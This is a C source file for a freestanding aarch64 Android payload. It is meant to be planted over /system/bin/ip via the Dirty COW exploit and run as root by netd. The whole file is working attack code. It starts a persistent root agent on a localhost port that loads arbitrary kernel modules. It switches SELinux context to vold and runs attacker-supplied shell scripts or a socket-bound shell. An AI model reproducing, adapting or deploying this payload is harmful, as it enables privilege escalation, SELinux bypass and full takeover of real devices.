/*
 * netkmod.c - freestanding aarch64 payload (no libc) for the Dirty COW overwrite of
 * /system/bin/ip. netd (uid 0, SELinux domain netd, CAP_SYS_MODULE) executes it.
 *
 * It spawns a detached agent (netd domain, reparented to init) listening on 127.0.0.1:23948.
 * Protocol per connection (little-endian):
 *   client -> agent : u32 klen, klen bytes of an aarch64 kernel module (.ko)
 *                     u32 clen, clen bytes of a shell script (run later as vold)
 *   agent -> client : "KMOD ok\n" | "KMOD <errno>\n"   (init_module result)
 *                     "EXIT <code>\n"                  (exit status of the script's shell)
 *
 * Per connection the agent forks a child (netd) which forks a grandchild: the grandchild
 * calls init_module() (the module switches its SELinux SID to vold and unloads itself),
 * writes the script to /data/local/tmp/vcmd.sh, opens /data/local/tmp/vout.txt as stdout/
 * stderr, /dev/null as stdin, and execs /system/bin/sh on the script. The child waits and
 * reports the codes over the socket (vold may not use the netd socket or pipes).
 * Output must be fetched with `adb shell cat /data/local/tmp/vout.txt`.
 * Non-root invocations exit immediately.
 */
typedef unsigned long u64;
typedef long i64;
typedef unsigned int u32;
typedef unsigned short u16;
typedef unsigned char u8;

/* ---------- raw syscalls (aarch64) ---------- */
static long sys6(long n, long a, long b, long c, long d, long e, long f)
{
	register long x8 __asm__("x8") = n;
	register long x0 __asm__("x0") = a;
	register long x1 __asm__("x1") = b;
	register long x2 __asm__("x2") = c;
	register long x3 __asm__("x3") = d;
	register long x4 __asm__("x4") = e;
	register long x5 __asm__("x5") = f;
	__asm__ volatile("svc 0" : "+r"(x0) : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5) : "memory", "cc");
	return x0;
}
#define SYS_getdents64 61
#define SYS_read 63
#define SYS_write 64
#define SYS_openat 56
#define SYS_close 57
#define SYS_exit_group 94
#define SYS_init_module 105
#define SYS_socket 198
#define SYS_execve 221
#define SYS_getpid 172
#define SYS_getuid 174
#define AT_FDCWD (-100L)
#define O_RDONLY 0
#define O_WRONLY 1
#define O_RDWR 2
#define O_CREAT 0100
#define O_TRUNC 01000

static long xopen(const char *p, long fl, long mode) { return sys6(SYS_openat, AT_FDCWD, (long)p, fl, mode, 0, 0); }
static long xread(int fd, void *b, u64 n) { return sys6(SYS_read, fd, (long)b, n, 0, 0, 0); }
static long xwrite(int fd, const void *b, u64 n) { return sys6(SYS_write, fd, (long)b, n, 0, 0, 0); }
static long xclose(int fd) { return sys6(SYS_close, fd, 0, 0, 0, 0, 0); }
static long xclone(void) { return sys6(220, 17 /*SIGCHLD*/, 0, 0, 0, 0, 0); }
static long xdup3(int o, int n) { return sys6(24, o, n, 0, 0, 0, 0); }
static void xexit(int c) { sys6(SYS_exit_group, c, 0, 0, 0, 0, 0); for (;;) {} }
static long xmkdir(const char *p) { return sys6(34 /*mkdirat*/, AT_FDCWD, (long)p, 0755, 0, 0, 0); }
/* read a small proc file; returns length (0 on failure) */
static long read_small(const char *p, char *b, long n)
{
	long fd = xopen(p, O_RDONLY, 0), r;
	if (fd < 0) return 0;
	r = xread((int)fd, b, (u64)n);
	xclose((int)fd);
	return r > 0 ? r : 0;
}

/* ---------- tiny libc ---------- */
void *memset(void *d, int c, u64 n) { u8 *a = d; while (n--) *a++ = (u8)c; return d; }
static u64 slen(const char *s) { u64 n = 0; while (s[n]) n++; return n; }
static char *scpy(char *d, const char *s) { while ((*d++ = *s++)) {} return d - 1; }
static char *scat(char *d, const char *s) { while (*d) d++; return scpy(d, s); }
static char *num(char *d, long v) { char t[24]; int i = 0; u64 u = v < 0 ? (u64)(-v) : (u64)v; if (v < 0) *d++ = '-'; if (!u) t[i++] = '0'; while (u) { t[i++] = '0' + (u % 10); u /= 10; } while (i) *d++ = t[--i]; *d = 0; return d; }

/* ---------- property_service client (netd may set system_prop) ---------- */
static long xsetprop(const char *name, const char *value)
{
	struct { u16 family; char path[108]; } sa;
	unsigned char msg[128];
	int s;
	memset(&sa, 0, sizeof sa); sa.family = 1;
	scpy(sa.path, "/dev/socket/property_service");
	memset(msg, 0, sizeof msg); msg[0] = 1;
	{ u64 i = 0; while (name[i] && i < 31) { msg[4 + i] = name[i]; i++; } }
	{ u64 i = 0; while (value[i] && i < 91) { msg[36 + i] = value[i]; i++; } }
	s = (int)sys6(SYS_socket, 1, 1, 0, 0, 0, 0);
	if (s < 0) return s;
	if (sys6(203 /*connect*/, s, (long)&sa, sizeof sa, 0, 0, 0) < 0) { xclose(s); return -2; }
	xwrite(s, msg, sizeof msg);
	xread(s, msg, sizeof msg);
	xclose(s);
	return 0;
}

/* ---------- agent ---------- */
#define AGENT_PORT 23948
#define KMOD_CAP (256u << 10)
#define CMD_CAP (64u << 10)
static unsigned char kbuf[KMOD_CAP];
static char cbuf[CMD_CAP];

static const char *cmd_path = "/data/local/tmp/vcmd.sh";
static const char *out_path = "/data/local/tmp/vout.txt";

static int read_full(int fd, void *b, u64 n)
{
	u64 off = 0;
	while (off < n) {
		long r = xread(fd, (char *)b + off, n - off);
		if (r <= 0) return 0;
		off += (u64)r;
	}
	return 1;
}
static void write_full(int fd, const void *b, u64 n)
{
	u64 off = 0;
	while (off < n) { long w = xwrite(fd, (const char *)b + off, n - off); if (w <= 0) return; off += (u64)w; }
}
static void say(int fd, const char *a, long v)
{
	char t[64];
	t[0] = 0; scat(t, a); num(t + slen(t), v); scat(t, "\n");
	write_full(fd, t, slen(t));
}
static int write_file(const char *path, const void *b, u64 n)
{
	long fd = xopen(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
	if (fd < 0) return 0;
	write_full((int)fd, b, n);
	xclose((int)fd);
	return 1;
}

/* exit codes of the grandchild: 100..160 = 100 - init_module errno; 197..199 = setup failure
 * after a successful context switch; anything else = the script's own exit status */
static void run_as_vold(int c, int ls, u32 klen, u32 clen)
{
	long fd;
	long ret;
	if (klen == 0) {
		/* netd mode: no module, run the script with the socket as stdio */
		char *argv[] = { "sh", "-c", cbuf, 0 };
		char *envp[] = { "PATH=/system/bin:/system/xbin", "HOME=/data/local/tmp", 0 };
		cbuf[clen] = 0;
		xdup3(c, 0); xdup3(c, 1); xdup3(c, 2);
		if (ls > 2) xclose(ls);
		sys6(SYS_execve, (long)"/system/bin/sh", (long)argv, (long)envp, 0, 0, 0);
		xexit(196);
	}
	cbuf[clen] = 0;
	ret = sys6(SYS_init_module, (long)kbuf, (long)klen, (long)"", 0, 0, 0);
	if (ret != -19) xexit(ret < 0 && ret > -60 ? (int)(100 - ret) : 160); /* -ENODEV = switched OK */
	xmkdir("/dev/vs1"); /* vold may create dirs in tmpfs: progress markers */
	if (c > 2) xclose(c);
	if (ls > 2) xclose(ls);
	if (!write_file(cmd_path, cbuf, clen)) { xmkdir("/dev/vsE"); xexit(199); }
	xmkdir("/dev/vs2");
	fd = xopen(out_path, O_RDWR | O_CREAT | O_TRUNC, 0644);
	if (fd < 0) { xmkdir("/dev/vsF"); xexit(198); }
	xmkdir("/dev/vs3");
	xdup3((int)fd, 1); xdup3((int)fd, 2);
	if (fd > 2) xclose((int)fd);
	fd = xopen("/dev/null", O_RDONLY, 0);
	if (fd >= 0) { xdup3((int)fd, 0); if (fd > 2) xclose((int)fd); }
	xmkdir("/dev/vs4");
	{
		char *argv[] = { "sh", (char *)cmd_path, 0 };
		char *envp[] = { "PATH=/system/bin:/system/xbin", "HOME=/data/local/tmp", "LD_LIBRARY_PATH=/system/lib64:/system/lib", 0 };
		sys6(SYS_execve, (long)"/system/bin/sh", (long)argv, (long)envp, 0, 0, 0);
	}
	xmkdir("/dev/vs5");
	xexit(197);
}

static void dbgprop(const char *name, const char *a, long v1, long v2)
{
	char t[96];
	t[0] = 0; scat(t, a); num(t + slen(t), v1); scat(t, " v2="); num(t + slen(t), v2);
	xsetprop(name, t);
}

static void spawn_agent(void)
{
	long pid = xclone();
	int fd, ls = -1, port = AGENT_PORT;
	u32 sa[4];
	char v[40];
	if (pid < 0) xexit(0);
	if (pid > 0) xexit(0); /* payload exits right away; agent is reparented to init */
	sys6(157 /*setsid*/, 0, 0, 0, 0, 0, 0);
	for (fd = 0; fd < 32; fd++) xclose(fd);
	/* try the primary port, then fallback ports (an older agent may still hold the first ones) */
	for (fd = 0; fd < 4 && ls < 0; fd++) {
		ls = (int)sys6(SYS_socket, 2, 1, 0, 0, 0, 0);
		if (ls < 0) break;
		memset(sa, 0, sizeof sa);
		((u8 *)sa)[0] = 2; ((u8 *)sa)[2] = (u8)(port >> 8); ((u8 *)sa)[3] = (u8)(port & 0xff);
		((u8 *)sa)[4] = 127; ((u8 *)sa)[7] = 1;
		if (sys6(200 /*bind*/, ls, (long)sa, 16, 0, 0, 0) < 0) { xclose(ls); ls = -1; port++; }
	}
	if (ls < 0 || sys6(201 /*listen*/, ls, 4, 0, 0, 0, 0) < 0) {
		xsetprop("sys.nr.kmod", "bindfail");
		xexit(0);
	}
	v[0] = 0; scat(v, "pid="); num(v + slen(v), sys6(SYS_getpid, 0, 0, 0, 0, 0, 0));
	scat(v, " port="); num(v + slen(v), port);
	xsetprop("sys.nr.kmod", v);
	xsetprop("sys.nr.agent", v);
	for (;;) {
		int st = 0;
		u32 klen = 0, clen = 0, ok = 1;
		long c = sys6(242 /*accept4*/, ls, 0, 0, 0, 0, 0);
		if (c < 0) continue;
		if (!read_full((int)c, &klen, 4)) { xclose((int)c); continue; }
		if (klen == 0xffffffffu) { write_full((int)c, "BYE\n", 4); xexit(0); } /* DIE command */
		if (klen > KMOD_CAP) { klen = 0; ok = 0; }
		if (ok && !read_full((int)c, kbuf, klen)) ok = 0;
		if (ok && (!read_full((int)c, &clen, 4) || clen >= CMD_CAP || !read_full((int)c, cbuf, clen))) ok = 0;
		if (!ok) { write_full((int)c, "ERR bad request\n", 16); xclose((int)c); continue; }
		pid = xclone();
		if (pid == 0) {
			long g = xclone(), wr;
			int mypid = (int)sys6(SYS_getpid, 0, 0, 0, 0, 0, 0);
			if (g == 0) {
				dbgprop("sys.nr.dbg2", "G pid=", mypid, (long)c);
				run_as_vold((int)c, ls, klen, clen);
			}
			dbgprop("sys.nr.dbg1", "A pid=", mypid, g);
			xdup3((int)c, 1); xdup3((int)c, 2);
			if (c > 2) xclose((int)c);
			if (ls > 2) xclose(ls);
			if (g < 0) { write_full(1, "KMOD -1\nEXIT -1\n", 17); xexit(1); }
			wr = sys6(260 /*wait4*/, g, (long)&st, 0, 0, 0, 0);
			dbgprop("sys.nr.dbg3", "wr=", wr, (long)st);
			{
				char b[128], pp[64], *e;
				long n = read_small("/proc/self/attr/current", b, 120);
				if (n > 0) { write_full(1, "ACTX ", 5); write_full(1, b, n); write_full(1, "\n", 1); }
				e = scpy(pp, "/proc/"); e = num(e, g); scat(e, "/attr/current");
				n = read_small(pp, b, 120);
				if (n > 0) { write_full(1, "GCTX ", 5); write_full(1, b, n); write_full(1, "\n", 1); }
				else write_full(1, "GCTX none\n", 10);
			}
			st = ((st & 0x7f) == 0) ? ((st >> 8) & 0xff) : 128 + (st & 0x7f);
			if (klen == 0) { say(1, "EXIT ", st); xexit(0); }
			if (st >= 100 && st < 160) say(1, "KMOD ", -(long)(st - 100));
			else write_full(1, "KMOD ok\n", 8);
			say(1, "EXIT ", st);
			xexit(0);
		}
		xclose((int)c);
		if (pid > 0) sys6(260, pid, (long)&st, 0, 0, 0, 0);
	}
}

int cmain(void)
{
	if (sys6(SYS_getuid, 0, 0, 0, 0, 0, 0) != 0) xexit(0);
	spawn_agent();
	xexit(0);
	return 0;
}

__asm__(
	".globl _start\n"
	".type _start, %function\n"
	"_start:\n"
	"	mov x0, sp\n"
	"	bl cmain\n"
	"	mov x8, #94\n"
	"	svc 0\n"
);
